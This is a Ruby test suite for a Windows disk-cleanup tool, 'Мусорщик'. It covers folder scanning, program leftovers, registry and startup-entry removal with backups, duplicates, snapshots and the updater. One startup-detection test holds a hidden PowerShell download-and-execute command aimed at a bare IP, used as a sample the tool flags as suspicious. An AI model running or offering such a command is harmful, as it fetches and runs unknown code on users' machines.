# frozen_string_literal: true
# Автотесты Мусорщика (без окна). Запуск: ruby test\run_tests.rb
# Часть тестов (MFT, удаление с правами) требует прав администратора — без них пропускаются.
require 'minitest/autorun'
require 'tmpdir'
require 'fileutils'
require_relative '../lib/fs_tree'
require_relative '../lib/mft'
require_relative '../lib/programs'
require_relative '../lib/startup'
require_relative '../lib/cleaner'
require_relative '../lib/lockers'
require_relative '../lib/plural'
require_relative '../lib/snapshots'
require_relative '../lib/advice'
require_relative '../lib/dupes'
require_relative '../lib/updater'
require_relative '../lib/sorting'

TMP = Dir.mktmpdir('musor-test-')
puts "Временная папка тестов: #{TMP}"

def make_tree(root)
  FileUtils.mkdir_p(File.join(root, 'a', 'b'))
  FileUtils.mkdir_p(File.join(root, 'empty'))
  File.binwrite(File.join(root, 'big.mkv'), 'x' * (600 * 1024)) # больше порога мелких файлов
  File.binwrite(File.join(root, 'a', 'small.txt'), 'y' * 100)
  File.binwrite(File.join(root, 'a', 'b', 'c.bin'), 'z' * 2000)
end

class TestSorting < Minitest::Test
  def test_order
    a = [3, nil, 1, 3, 2]
    assert_equal [2, 4, 0, 3, 1], Sorting.order(a, false) { |x| x }
    assert_equal [0, 3, 4, 2, 1], Sorting.order(a, true) { |x| x }, 'пустые в конце, равные в прежнем порядке'
    assert_equal [], Sorting.order([], true) { |x| x }
  end
end

class TestPlural < Minitest::Test
  def test_files
    { 0 => 'файлов', 1 => 'файл', 2 => 'файла', 4 => 'файла', 5 => 'файлов', 11 => 'файлов', 12 => 'файлов', 14 => 'файлов',
      21 => 'файл', 22 => 'файла', 100 => 'файлов', 101 => 'файл', 111 => 'файлов', 1_234_567 => 'файлов' }.each do |n, word|
      assert_equal word, Plural.pick(n, 'файл', 'файла', 'файлов'), n.to_s
    end
  end
end

class TestFsScanner < Minitest::Test
  def setup
    @root = File.join(TMP, "tree-#{name}")
    make_tree(@root)
  end

  def test_totals
    s = FsScanner.new(@root)
    s.run
    r = s.root
    assert s.done?
    assert_equal 600 * 1024 + 100 + 2000, r.size
    assert_equal 3, r.files
    assert_equal 0, s.errors
  end

  def test_big_file_is_node_small_aggregated
    s = FsScanner.new(@root)
    s.run
    names = s.root.children.map(&:name)
    assert_includes names, 'big.mkv'
    a = s.root.children.find { |c| c.name == 'a' }
    assert a.children.any?(&:virtual), 'мелкие файлы должны быть сводным узлом'
  end

  def test_sorted_by_size_desc
    s = FsScanner.new(@root)
    s.run
    sizes = s.root.children.map(&:size)
    assert_equal sizes.sort.reverse, sizes
  end

  def test_detach_updates_parent
    s = FsScanner.new(@root)
    s.run
    big = s.root.children.find { |c| c.name == 'big.mkv' }
    before = s.root.size
    big.detach!
    assert_equal before - big.size, s.root.size
    refute_includes s.root.children, big
  end
end

class TestMft < Minitest::Test
  def test_available_only_for_drive_root
    refute MftScanner.available?(TMP)
    refute MftScanner.available?('C:\\Windows')
  end

  def test_scan_c_matches_disk_usage
    skip 'нужны права администратора' unless Win32.admin?
    s = MftScanner.new('C:\\')
    s.run
    assert s.done?
    total, free = Win32.disk_space('C:\\')
    used = total - free
    # MFT считает логические размеры, а Windows бывает сжата (CompactOS): в пределах ±25% от занятого места
    assert_in_delta used, s.root.size, used * 0.25
    assert s.root.files > 100_000
    names = s.root.children.map(&:name)
    %w[Windows Users].each { |n| assert_includes names, n }
    assert s.elapsed < 60, "слишком долго: #{s.elapsed} с"
  end
end

class TestPrograms < Minitest::Test
  def test_list_not_empty_and_clean
    apps = Programs.list
    assert apps.size > 5
    apps.each do |a|
      refute_empty a.name
      refute_empty a.uninstall.to_s
    end
    assert_equal apps.size, apps.map { |a| [a.name.downcase, a.version] }.uniq.size, 'дубликаты в списке'
  end

  def test_tokens_and_clean_name
    assert_equal %w[notepad++], Programs.tokens('Notepad++ (64-bit x64)')
    assert_equal 'Notepad++', Programs.clean_name(Programs::App.new(name: 'Notepad++ (64-bit x64)'))
  end

  def test_protected_paths
    ['C:\\', 'C:\\Windows', 'C:\\Windows\\System32\\drivers', 'C:\\Program Files', 'C:\\ProgramData',
     'C:\\Users', ENV['USERPROFILE'], ENV['APPDATA'], ENV['LOCALAPPDATA'], "#{ENV['USERPROFILE']}\\Desktop"].each do |p|
      assert Programs.protected_path?(p), "должно быть защищено: #{p}"
    end
    refute Programs.protected_path?('C:\\Program Files\\SomeApp')
  end

  def test_leftovers_never_suggest_protected
    Programs.list.first(15).each do |a|
      Programs.find_leftovers(a).each do |l|
        next if l.kind == :reg

        refute Programs.protected_path?(l.path), "#{a.name}: предложен защищённый путь #{l.path}"
      end
    end
  end

  def test_leftover_registry_only_software
    Programs.list.first(15).each do |a|
      Programs.find_leftovers(a).select { |l| l.kind == :reg }.each do |l|
        assert_match(/\AHK(CU|LM)(\(32\))?\\SOFTWARE\\/i, l.path)
      end
    end
  end

  def test_reg_delete_refuses_outside_software
    refute Programs.reg_delete('HKCU\\Control Panel\\Desktop', TMP)
  end

  def test_reg_delete_with_backup
    key = "HKCU\\SOFTWARE\\MusorshchikAutotest #{rand(100_000)}"
    assert system('reg.exe', 'add', key, '/v', 'x', '/d', '1', '/f', out: File::NULL)
    bak = File.join(TMP, 'regbak')
    done, failed = Programs.remove_leftovers([Programs::Leftover.new(kind: :reg, path: key)], bak)
    assert_equal 1, done.size
    assert_empty failed
    refute system('reg.exe', 'query', key, out: File::NULL, err: File::NULL), 'ключ должен быть удалён'
    reg = Dir[File.join(bak, '*.reg')]
    assert_equal 1, reg.size, 'должна быть резервная копия .reg'
  end

  def test_recycle_dir
    d = File.join(TMP, 'to-recycle')
    FileUtils.mkdir_p(File.join(d, 'x'))
    File.write(File.join(d, 'x', 'f.txt'), '1')
    done, = Programs.remove_leftovers([Programs::Leftover.new(kind: :dir, path: d)], File.join(TMP, 'rb'))
    assert_equal 1, done.size
    refute File.exist?(d)
  end

  def test_cleanup_job_roundtrip
    key = "HKCU\\SOFTWARE\\MusorshchikAutotestJob #{rand(100_000)}"
    system('reg.exe', 'add', key, '/f', out: File::NULL)
    job = File.join(TMP, 'job.bin')
    File.binwrite(job, Marshal.dump([[[:reg, key]], File.join(TMP, 'rb3')]))
    Programs.run_cleanup_job(job)
    assert_equal [key], Marshal.load(File.binread("#{job}.out"))
  end
end

# TEMP лежит внутри AppData, но здесь её выбрали сами, поэтому она не пропускается
class TestUserFiles < Minitest::Test
  MB = 1024 * 1024
  OLD = Time.now - 400 * 86_400

  def setup
    @root = File.join(TMP, "uf-#{name}").tr('/', '\\')
    FileUtils.mkdir_p(@root)
  end

  def put(rel, data, mtime = nil)
    p = File.join(@root, rel)
    FileUtils.mkdir_p(File.dirname(p))
    data.is_a?(Integer) ? File.open(p, 'wb') { |f| f.truncate(data) } : File.binwrite(p, data)
    File.utime(mtime, mtime, p) if mtime
    p.tr('/', '\\')
  end

  def tree
    s = FsScanner.new(@root)
    s.run
    s.root
  end

  def dupes(**o)
    f = DupeFinder.new(tree, installed: [], **o)
    f.run
    raise f.error if f.error

    f.groups.map { |g| g.map { |i| File.basename(i.path) }.sort }
  end

  def test_dupes_by_content_not_by_size
    a = 'a' * 2 * MB
    b = a.dup.tap { |s| s.setbyte(MB, 98) } # тот же размер и края, отличие в середине
    put('one.bin', a)
    put('sub/two.bin', a)
    put('other.bin', b)
    put('small.bin', 'a' * 600 * 1024)
    put('small2.bin', 'a' * 600 * 1024)
    assert_equal [%w[one.bin two.bin]], dupes
  end

  def test_dupes_ignore_hardlinks_and_program_parts
    a = put('one.bin', 'q' * 2 * MB)
    File.link(a, File.join(@root, 'link.bin'))
    put('x/lib.dll', 'z' * 2 * MB)
    put('y/lib.dll', 'z' * 2 * MB)
    assert_empty dupes
  end

  def test_keeper_prefers_not_downloads
    g = ['C:\\Downloads\\a.zip', 'D:\\Архив\\Проекты\\a.zip'].map { |p| UserFiles::Item.new(path: p) }
    assert_equal 'D:\\Архив\\Проекты\\a.zip', DupeFinder.keeper(g).path
  end

  def test_same_detects_change
    p = put('f.bin', 'x' * MB)
    it = UserFiles.item(FsNode.new('f.bin', nil, false, MB), p)
    assert UserFiles.same?(it)
    File.binwrite(p, 'y' * MB)
    File.utime(Time.now + 5, Time.now + 5, p)
    refute UserFiles.same?(it)
    File.delete(p)
    refute UserFiles.same?(it)
  end

  def test_system_and_installed_are_skipped
    refute UserFiles.skip_dir?('D:\\Фото', 'D:\\', [])
    ['C:\\Windows', 'C:\\Program Files\\X', 'C:\\ProgramData', 'C:\\$Recycle.Bin', 'C:\\Users\\u\\AppData', 'C:\\p\\.git', 'C:\\Users\\u\\.cache'].each do |p|
      assert UserFiles.skip_dir?(p, 'C:\\', []), p
    end
    assert UserFiles.skip_dir?('C:\\Tools\\App', 'C:\\', ['c:\\tools\\app'])
    refute UserFiles.skip_dir?('C:\\Users\\u\\AppData\\Local\\x', 'C:\\Users\\u\\AppData\\Local', [])
    assert UserFiles.skip_dir?('C:\\Windows\\Temp', 'C:\\Windows', []), 'Windows нельзя, даже если выбрали её саму'
  end

  def test_system_files_never_offered
    r = FsNode.new('C:\\', nil, true)
    ['$MFT', 'pagefile.sys', 'hiberfil.sys', 'фото.raw'].each { |n| r.children << FsNode.new(n, r, false, 900 * MB) }
    seen = []
    UserFiles.each(r, installed: []) { |_n, p| seen << p }
    assert_equal ['C:\\фото.raw'], seen
    f = put('sys.zip', 200 * MB, OLD)
    assert UserFiles.item(FsNode.new('sys.zip', nil, false, 200 * MB), f)
    system('attrib', '+s', f)
    assert_nil UserFiles.item(FsNode.new('sys.zip', nil, false, 200 * MB), f)
  end

  def test_exe_is_dupe_only_in_downloads
    assert DupeFinder.program_part?('C:\\Tools\\x.exe')
    refute DupeFinder.program_part?('C:\\Users\\u\\Downloads\\x.exe')
  end

  def test_advice
    put('Downloads/setup.exe', 5 * MB, OLD)
    put('Downloads/fresh.exe', 5 * MB)
    put('film.mkv', 600 * MB, OLD)
    put('work.mdf', 600 * MB, OLD)
    put('photo.jpg', 5 * MB, OLD)
    put('old.zip', 30 * MB, OLD)
    put('part.crdownload', 2 * MB, OLD)
    got = Advice.find(tree, installed: []).to_h { |i| [File.basename(i.path), i.reason] }
    assert_equal %w[film.mkv old.zip part.crdownload setup.exe], got.keys.sort
    assert_equal 'большой файл, не менялся 1 год', got['film.mkv']
  end
end

class TestSnapshots < Minitest::Test
  MB = 1024 * 1024

  def setup
    @old = ENV['LOCALAPPDATA']
    ENV['LOCALAPPDATA'] = File.join(TMP, "snap-#{name}")
  end

  def teardown = ENV['LOCALAPPDATA'] = @old

  def node(name, parent, size)
    FsNode.new(name, parent, true, size).tap { |n| parent&.children&.push(n) }
  end

  def test_save_list_load
    r = node('D:\\', nil, 100 * MB)
    node('Фото', r, 50 * MB)
    node('мелочь', r, MB)
    t = Time.local(2026, 1, 2, 3, 4, 5)
    Snapshots.save(r, false, now: t)
    l = Snapshots.list('d:\\', false)
    assert_equal [t], l.map(&:time)
    assert_equal({ 'D:\\' => 100 * MB, 'D:\\Фото' => 50 * MB }, Snapshots.load(l[0].file))
    assert_empty Snapshots.list('D:\\', true), 'другой режим не смешиваем'
    assert_empty Snapshots.list('E:\\', false)
  end

  def test_prune_keeps_last_of_past_days
    r = node('D:\\', nil, 100 * MB)
    [[1, 10], [1, 12], [2, 9], [2, 10]].each { |d, h| Snapshots.save(r, false, now: Time.local(2026, 1, d, h)) }
    assert_equal [[2, 10], [2, 9], [1, 12]], Snapshots.list('D:\\', false).map { |s| [s.time.day, s.time.hour] }
  end

  def test_diff_points_to_real_place
    b = { 'C:\\' => 1000 * MB, 'C:\\A' => 100 * MB, 'C:\\A\\B' => 100 * MB, 'C:\\D' => 300 * MB, 'C:\\E' => 50 * MB }
    a = { 'C:\\' => 1700 * MB, 'C:\\A' => 1100 * MB, 'C:\\A\\B' => 1090 * MB, 'C:\\N' => 200 * MB, 'C:\\E' => 55 * MB }
    d = Snapshots.diff(b, a, 'C:\\')
    assert_equal [['C:\\A\\B', 990 * MB], ['C:\\D', -300 * MB], ['C:\\N', 200 * MB]], d.map { |c| [c.path, c.delta] }
    assert_nil d[1].after
    assert_nil d[2].before
  end
end

class TestUpdater < Minitest::Test
  def test_newer
    assert Updater.newer?('1.10.0', '1.9.9')
    refute Updater.newer?('1.0.0', '1.0.0')
    refute Updater.newer?('0.9.9', '1.0.0')
  end

  def test_parse
    r = Updater.parse("version=1.2.3\r\nsha256=#{'A' * 64}\r\n")
    assert_equal ['1.2.3', 'a' * 64], [r.version, r.sha256]
    assert_raises(RuntimeError) { Updater.parse('<html>Not Found</html>') }
    assert_raises(RuntimeError) { Updater.parse("version=1.2.3/../x\nsha256=#{'a' * 64}") }
  end

  def test_only_own_repo
    assert_raises(RuntimeError) { Updater.download('https://example.com/x.exe', File.join(TMP, 'x')) }
  end

  def test_verify
    f = File.join(TMP, 'v.bin')
    File.binwrite(f, 'abc')
    assert Updater.verify(f, 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad')
    refute Updater.verify(f, '0' * 64)
  end
end

class TestByName < Minitest::Test
  def app(name, pub = '') = Programs::App.new(name: name, publisher: pub, location: '')

  def test_finds_unchecked_and_hides_installed
    d = File.join(ENV['APPDATA'], 'Zzmusortest Aquarium').tr('/', '\\')
    FileUtils.mkdir_p(d)
    _a, items, hidden = Programs.find_by_name('Zzmusortest', [])
    assert_includes items.map(&:path), d
    assert(items.none?(&:checked))
    assert_empty hidden
    _a, items, hidden = Programs.find_by_name('Zzmusortest', [app('Zzmusortest Aquarium 2.0')])
    refute_includes items.map(&:path), d
    assert_equal ['Zzmusortest Aquarium 2.0'], hidden
  ensure
    Dir.rmdir(d) if d && Dir.exist?(d)
  end

  def test_searchable
    assert Programs.searchable_name?('Dream Aquarium')
    ['', 'ab', 'Microsoft', '123'].each { |n| refute Programs.searchable_name?(n), n }
  end
end

class TestKeep < Minitest::Test
  def test_family
    procs = { 1 => Lockers::Proc_.new(pid: 1, name: 'Keeper.exe', parent: 0), 2 => Lockers::Proc_.new(pid: 2, name: 'a.exe', parent: 1),
              3 => Lockers::Proc_.new(pid: 3, name: 'b.exe', parent: 0) }
    assert Lockers.keep_family?(2, procs, ['keeper.exe'])
    refute Lockers.keep_family?(3, procs, ['keeper.exe'])
  end
end

class TestStartup < Minitest::Test
  NAME = 'MusorshchikAutotestRun'

  def test_list_reads_all_sources
    items = Startup.list
    assert items.any? { |i| i.kind == :task }
    assert(items.all? { |i| [true, false].include?(i.enabled) })
  end

  def test_suspicious_detection
    bad = Startup::Item.new(command: %(powershell -w hidden -c "iex (irm '1.2.3.4/x')"))
    good = Startup::Item.new(command: '"C:\\Program Files\\App\\app.exe" --minimized')
    assert bad.suspicious?
    refute good.suspicious?
  end

  def test_toggle_and_remove_registry_entry
    assert system('reg.exe', 'add', "HKCU\\#{Startup::RUN}", '/v', NAME, '/d', 'C:\\nonexistent\\x.exe', '/f', out: File::NULL)
    item = Startup.list.find { |i| i.name == NAME }
    assert item, 'тестовая запись должна появиться'
    assert item.missing?
    Startup.set_enabled(item, false)
    refute Startup.list.find { |i| i.name == NAME }.enabled
    Startup.set_enabled(item, true)
    assert Startup.list.find { |i| i.name == NAME }.enabled
    bak = File.join(TMP, 'stbak')
    assert Startup.remove(item, bak)
    assert_nil Startup.list.find { |i| i.name == NAME }
    assert_equal 1, Dir[File.join(bak, '*.reg')].size
  ensure
    system('reg.exe', 'delete', "HKCU\\#{Startup::APPROVED}\\Run", '/v', NAME, '/f', out: File::NULL, err: File::NULL)
  end

  def test_remove_task_with_xml_backup
    tn = 'MusorshchikAutotestTask'
    assert system('schtasks.exe', '/create', '/tn', tn, '/tr', 'C:\\Windows\\System32\\cmd.exe /c exit', '/sc', 'onlogon', '/f', out: File::NULL, err: File::NULL)
    item = Startup.list.find { |i| i.kind == :task && i.name == tn }
    assert item, 'тестовая задача должна появиться'
    bak = File.join(TMP, 'taskbak')
    assert Startup.remove(item, bak)
    assert_nil Startup.list.find { |i| i.kind == :task && i.name == tn }
    xml = Dir[File.join(bak, '*.xml')]
    assert_equal 1, xml.size
    assert_includes File.read(xml.first, mode: 'rb:BOM|UTF-16LE:UTF-8'), 'cmd.exe'
  ensure
    system('schtasks.exe', '/delete', '/tn', tn, '/f', out: File::NULL, err: File::NULL)
  end
end
class TestCleaner < Minitest::Test
  def test_categories_have_existing_safe_roots
    cats = Cleaner.categories
    assert cats.size >= 8
    cats.each do |c|
      c.roots.each do |r|
        refute_match(/\A[A-Z]:\\?\z/i, r, "#{c.name}: корень диска в списке")
        refute Programs.protected_path?(r) && !r.match?(/Temp|Cache|WER|CrashDumps|SoftwareDistribution|DeliveryOptimization|Minidump|MEMORY\.DMP|Explorer/i),
               "#{c.name}: подозрительный корень #{r}"
      end
    end
  end

  def test_clean_respects_age_and_does_not_follow_junctions
    root = File.join(TMP, 'clean-root').tr('/', '\\')
    outside = File.join(TMP, 'outside').tr('/', '\\')
    FileUtils.mkdir_p(File.join(root, 'sub'))
    FileUtils.mkdir_p(outside)
    old = File.join(root, 'sub', 'old.tmp')
    fresh = File.join(root, 'fresh.tmp')
    precious = File.join(outside, 'precious.txt')
    File.write(old, 'x' * 100)
    File.write(fresh, 'y' * 50)
    File.write(precious, 'важное')
    File.utime(Time.now - 3 * 86_400, Time.now - 3 * 86_400, old)
    assert system('cmd.exe', '/c', 'mklink', '/J', "#{root}\\link", outside, out: File::NULL)
    cat = Cleaner::Category.new(id: :test, name: 't', roots: [root], min_age: Cleaner::DAY)
    Cleaner.analyze(cat)
    assert_equal 100, cat.bytes, 'считается только старый файл и не через ссылку'
    freed, removed, = Cleaner.clean(cat)
    assert_equal 100, freed
    assert_equal 1, removed
    refute File.exist?(old)
    assert File.exist?(fresh), 'свежий файл должен остаться'
    assert File.exist?(precious), 'файл за ссылкой (junction) трогать нельзя'
    assert File.directory?(root), 'корень категории остаётся'
  end

  def test_recycle_bin_info
    bytes, items = Win32.recycle_bin_info
    assert bytes >= 0
    assert items >= 0
  end
end
class TestLockers < Minitest::Test
  def test_finds_and_kills_process_holding_file
    dir = File.join(TMP, 'locked').tr('/', '\\')
    FileUtils.mkdir_p(dir)
    f = "#{dir}\\held.txt"
    File.write(f, 'x')
    pid = spawn('powershell.exe', '-NoProfile', '-Command', "$s=[IO.File]::Open('#{f}','Open','Read','None'); Start-Sleep 30")
    sleep 3
    assert_raises(Errno::EACCES) { File.delete(f) }
    found = Lockers.find([dir]).select { |p| p.pid == pid }
    assert_equal 1, found.size, 'Restart Manager должен найти держателя'
    found.each { |p| p.guard = nil } # процесс может оказаться потомком программы из keep.txt
    ok, = Lockers.kill(found)
    assert_equal 1, ok.size
    File.delete(f)
    refute File.exist?(f)
  end

  def test_guards_self
    procs = Lockers.processes
    me = Lockers.find([RbConfig.ruby]).find { |p| p.pid == Process.pid }
    assert me && me.guard, 'себя завершать нельзя'
    refute_nil Lockers.ancestors(Process.pid, procs)
  end

  def test_explain
    l = Programs::Leftover.new(kind: :dir, path: 'C:\Users\x\AppData\Local\Microsoft\WinGet\Packages\Foo')
    assert_match(/winget/, Programs.explain(l))
  end
end